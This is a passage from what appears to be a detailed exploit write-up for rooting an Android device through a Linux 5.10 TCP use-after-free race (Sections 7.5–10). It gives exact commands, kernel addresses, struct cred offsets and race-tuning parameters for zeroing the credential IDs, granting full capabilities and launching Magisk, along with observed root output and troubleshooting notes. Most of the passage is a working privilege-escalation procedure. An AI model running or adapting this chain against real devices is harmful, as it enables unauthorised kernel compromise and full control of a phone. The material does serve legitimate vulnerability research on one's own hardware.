BINGSU_CRED=0xffffff8782f876c0 site=0xffffffe85ac0b370 pid=30799
```

### 7.5 Zero all eight ID fields

Each field is a separate gate win and a separate 32-bit subtract of the shell
id `2000`. The holder's cred layout and the matching `/proc/<pid>/status` slots:

| Field | Target | `/proc/<pid>/status` slot |
|---|---|---|
| `uid` | `cred+4` | `Uid:` real |
| `gid` | `cred+8` | `Gid:` real |
| `suid` | `cred+12` | `Uid:` saved |
| `sgid` | `cred+16` | `Gid:` saved |
| `euid` | `cred+20` | `Uid:` effective |
| `egid` | `cred+24` | `Gid:` effective |
| `fsuid` | `cred+28` | `Uid:` filesystem |
| `fsgid` | `cred+32` | `Gid:` filesystem |

The orchestrator runs one-attempt processes, checks the exact field in
`/proc/<pid>/status` after every `SURVIVED`, retries on a miss/no-op, refuses to
run after a reboot, and only touches the marker when all eight slots read zero.
For the caps + Magisk flow, pass `-NoRelease` so the marker stays untouched
until 7.6 and 7.7 are verified:

```powershell
.\src\bingsu_zero_rest.ps1 -CredHex ffffff8782f876c0 -HolderPid 30799 -NoRelease
```

For a manual single field (here `gid = cred+8`):

```powershell
.\src\invoke_full.ps1 -Attempts 1 -Base 380000 -Delay 80 -Hot 620 -Mode 0 `
  -Payload 4096 -Diag 0 -SleepUs 1000000 `
  -Target 0xffffff8782f876c8 -Value 2000 -Users 1 `
  -Destructor 0xffffffe85be400c0 -Sf 0 -SpyV 0 -SpyCpu 1 -SpyOoo 0 `
  -ExtraV 0 -SpinHold 0 -Hop 0 -RpHot 0 -Bin uar_exp_m16 -TimeoutSec 60 -Tag gid
```

**Never write the same field twice.** The primitive subtracts; a second subtract
on a field already at 0 underflows it to `0xfffff830`.

With the default release, the holder prints the ID proof and execs
`/system/bin/id`:

```
MARKER seen
PRE uid=0/0/0/0 gid=0/0/0/0
SETUID0 rc=0 errno=0
SETGID0 rc=0 errno=0
POST uid=0/0/0/0 gid=0/0/0/0
BINGSU_ROOT_OK
uid=0(root) gid=0(root) groups=0(root),1004(input),1007(log),1011(adb),
1015(sdcard_rw),1028(sdcard_r),1078(ext_data_rw),1079(ext_obb_rw),
3001(net_bt_admin),3002(net_bt),3003(inet),3006(net_bw_stats),
3009(readproc),3011(uhid),3012(readtracefs)
context=u:r:shell:s0
```

Evidence: `evidence/bingsu_hold_full.log`, `evidence/bingsu_zero_rest.log`,
plus the earlier single-field proof in `evidence/exp_credU2.log` and
`evidence/credhold_root.log`.

### 7.6 Give the root capabilities (two writes)

Zeroing the IDs does not create capabilities. With `securebits=0` and a full
`cap_bset`, the kernel grants full permitted/effective caps on the next exec, so
only two raw writes are needed:

| Field | Offset | Address (boot `c6c14247…`) | From → to | Subtract |
|---|---|---|---|---|
| `securebits` | `cred+36` | `0xffffff8782fce324` | `47 → 0` | `47` |
| `cap_bset` | `cred+64` | `0xffffff8782fce340` | `0xc0 → 0xffffffff` | `0xc1` (193) |

```powershell
.\src\bingsu_caps.ps1 -CredHex ffffff8782fce300 -HolderPid 23878 `
  -Destructor 0xffffffd8c68400c0 -RemoteLog /data/local/tmp/bingsu_hold2.log `
  -OuterRounds 40 -RunsPerRound 1
```

The script aborts unless all eight IDs read zero, refuses to start unless
`securebits` is `47` and `cap_bset` is the observed `0xc0`, checks the exact
field after every `SURVIVED`, and supports `-SkipSecurebits` for a rerun after
`securebits` already landed. Do not write `cap_inheritable`, `cap_permitted`,
`cap_effective`, or `cap_ambient`; the exec recomputes them.

Worked example on boot `c6c14247…`: `securebits` landed on attempt 6 and
`cap_bset` on attempt 3 (`evidence/exp_bzcap_securebits_61.log`,
`evidence/exp_bzcap_cap_bset_31.log`). At that point the holder still shows
`CapPrm/CapEff = 0` and `CapBnd = 0xffffffff`; that is expected before exec.

### 7.7 Release into Lantern Magisk

```powershell
.\src\bingsu_release.ps1 -HolderPid 23878 -WaitSeconds 600
```

The release script re-reads `/proc/<pid>/status` and refuses to touch the marker
unless all eight IDs are zero, `securebits=0`, and `cap_bset=0xffffffff`. The
holder prints `BINGSU_ROOT_OK`, execs `bingsu_payload.sh`, and the payload runs
Lantern's `session.sh`. After the exec the process reports real UID/GID 0 with
`CapEff/CapBnd = 0xffffffff`, then `session.sh` brings up `magiskd`.

Requires the Lantern helpers and APK already staged in `/data/local/tmp`
(`asuid`, `fixdir`, `submount`, `rb_daemon`, `rb_su`, `librootbeer_su.so`,
`session.sh`, `guard.sh`, `singularity_magisk.sh`, `singularity-Magisk.apk`).
The payload is runtime-only: it starts `magiskd` and overlays `/system/bin`
with a 16 MB tmpfs so `su`/`magisk` have the same dev:inode as the daemon. No
partition is written or remounted. `/data/adb` (normal Magisk state) persists;
the daemon and the `/system/bin` mirror end at reboot.

### 7.8 Raw argv form

`invoke_full.ps1` passes 37 positional arguments to `uar_exp_m16`:

```
Attempts Base Delay 0 Hot Mode Payload Diag SleepUs
Target Value Users 0 0 0 0 Sf 0 4 2 3
0 0 0 0 0 0 0 0 SpyV SpyCpu SpyOoo ExtraV Destructor SpinHold Hop RpHot
```

The successful `uid` write in the full-cred run was:

```bash
cd /data/local/tmp
nohup ./uar_exp_m16 1 380000 80 0 620 0 4096 0 1000000 \
  0xffffff8782f876c4 2000 1 0 0 0 0 0 0 4 2 3 \
  0 0 0 0 0 0 0 0 0 1 0 0 \
  0xffffffe85be400c0 0 0 0 > exp_cred.log 2>&1 &
```

Change only the target (and tag) for the remaining fields; the value stays
`2000` because every ID starts at the shell id.

---

## 8. What was actually observed

Full-credential run (`evidence/bingsu_hold_full.log`):

```
WAIT uid=0/0/0/0 gid=0/0/0/0
MARKER seen
PRE uid=0/0/0/0 gid=0/0/0/0
SETUID0 rc=0 errno=0
SETGID0 rc=0 errno=0
POST uid=0/0/0/0 gid=0/0/0/0
BINGSU_ROOT_OK
uid=0(root) gid=0(root) groups=0(root),1004(input),1007(log),1011(adb),
1015(sdcard_rw),1028(sdcard_r),1078(ext_data_rw),1079(ext_obb_rw),
3001(net_bt_admin),3002(net_bt),3003(inet),3006(net_bw_stats),
3009(readproc),3011(uhid),3012(readtracefs)
context=u:r:shell:s0
```

The stage log shows each field landing separately (`verify gid=0`,
`verify suid=0`, … `FINAL uid=0/0/0/0 gid=0/0/0/0` in
`evidence/bingsu_zero_rest.log`). The earlier first-root run stopped after
`cred->uid`; its evidence is still in `evidence/credhold_root.log`.

This is a real kernel credential change, not a userspace `id` spoof: the
`setuid(0)`/`setgid(0)` syscalls returned 0 and the kernel's `getuid()`,
`geteuid()`, and `/proc/self/status` all reported zero.

Capabilities + Lantern Magisk (boot `c6c14247…`,
`evidence/bingsu_hold2_boot_c6c14247.log`,
`evidence/lantern_session_boot_c6c14247.log`):

```
WAIT SECUREBITS=0
WAIT CapBnd: 00000000ffffffff
PRE uid=0/0/0/0 gid=0/0/0/0
PRE CapEff: 0000000000000000
BINGSU_ROOT_OK
EXEC payload=/data/local/tmp/bingsu_payload.sh
--- identity ---
uid=0(root) gid=0(root) groups=0(root),1004(input),1007(log),...
CapEff: 00000000ffffffff
CapBnd: 00000000ffffffff
...
root_backend=magisk
magiskd=28653
magisk_ver=1db2ceaf:MAGISK:D
85:2 /system/bin/magisk
85:2 /system/bin/su
85:2 /proc/28653/exe
uid=10183(u0_a183) gid=10183(u0_a183) ...     # asuid 10183 id
uid=0(root) ... context=u:r:magisk:s0          # asuid 10183 su -c id
```

The pre-exec holder still had `CapEff=0`; the full caps appear only after the
`execve`, which is exactly the Linux 5.10 `handle_privileged_root()` behavior.
`/system/bin/magisk` and `/system/bin/su` share a dev:inode with the running
`magiskd` executable (`85:2`), so Magisk's `is_client()` inode check passes for
both the shell and an app UID. `/system/bin` is a runtime tmpfs mirror; `/`,
`/system_ext`, `/vendor`, and `/product` remain read-only.

---

## 9. Caveats and failed attempts (honest notes)

* **`Hot 620`, not 1000.** Hot 1000 builds a 1014-instruction filter; the
  converted cBPF program exceeds `optmem_max = 20480` and
  `SO_ATTACH_FILTER` fails with ENOMEM before the race
  (`make_victim: attach 12`). All successful runs used `cbpflen=634, hot=620`.
* **One attempt per process.** All successful destructor writes won the gate at
  attempt 1. Later attempts showed slab drift; a users=1 data-only SELinux
  attempt that won at attempt 4 reached `TRIGGER` and rebooted. The loops here
  launch one-attempt processes and repeat.
* **Use the destructor path.** `-Destructor 0` is the inlined data-only path.
  A users=1 data-only write on `selinux_state` reached `TRIGGER` and crashed.
  The working path is `-Users 1 -Destructor <stub15>`.
* **Do not trust the downloaded stable header for struct cred.** The running
  Qualcomm 5.10 tree uses 4-byte `usage`; the first working attempt at
  `cred+8` zeroed gid, which proved the write landed but not the uid. BTF
  settled the layout: uid is at `cred+4`.
* **The primitive subtracts.** A target value below the decrement underflows
  32-bit. Use aligned targets with a known value.
* **The credential root is transient; Magisk is the live part.** The holder
  execs the payload and becomes the Magisk bootstrap; `magiskd` then stays up in
  `u:r:magisk:s0` until reboot. Nothing is installed on a partition, so a reboot
  removes the daemon and the `/system/bin` tmpfs mirror (`/data/adb` state
  persists).
* **IDs alone are not capabilities.** The shell credential copied by
  `prepare_creds()` has `CapInh/Prm/Eff/Amb = 0` and securebits `47`. Zeroing
  the IDs does not create capabilities. Two writes — `securebits 47 → 0` and
  `cap_bset 0xc0 → 0xffffffff` — are enough because the next exec as euid 0
  recomputes permitted/effective from `cap_bset`. Verified on boot `c6c14247…`:
  `CapEff=0` before exec, `CapEff=0xffffffff` after.
* **The zeroing stage is the slow part.** On boot `c6c14247…` it took ~70
  single-attempt gates over ~17.5 min. A 12-minute silence was PowerShell
  `| Out-String` buffering the whole batch, not a hung race; redirect long runs
  to a file instead of piping through `Out-String`. The two-write cap stage is
  the safe speedup; the ID fields still need one gate win each, and device load
  strongly affects the miss rate.
* **A reboot undoes everything.** SELinux returns to Enforcing, the perf
  paranoid setting resets, the KASLR slide changes, and the holder's IDs/caps
  revert to `2000`/`0`. Start from 7.1.
* **No partition writes, no flash, no remount.** Only tmpfs mounts
  (`/debug_ramdisk`, `/system/bin`) are added at runtime; the device was not
  wiped or reflashed.

---

## 10. References

* CVE-2026-143204 — Linux 5.10 TCP Use-After-Rebirth race.
* Hyunwoo Kim — public Use-After-Rebirth PoC; the race stage in `uar_exp.c` is
  adapted from it.
* Linux 5.10 `net/core/skbuff.c` and `include/linux/cred.h` for the release and
  credential semantics.
* Linux 5.10 `security/commoncap.c` (`handle_privileged_root()`) for the
  exec-time capability recomputation.
* `ROOTBEER-Lantern` (user-authored, authorized) — runtime Magisk payload
  `session.sh` / `singularity_magisk.sh`; its patched CVE-2026-98260 plant
  primitive was not used.
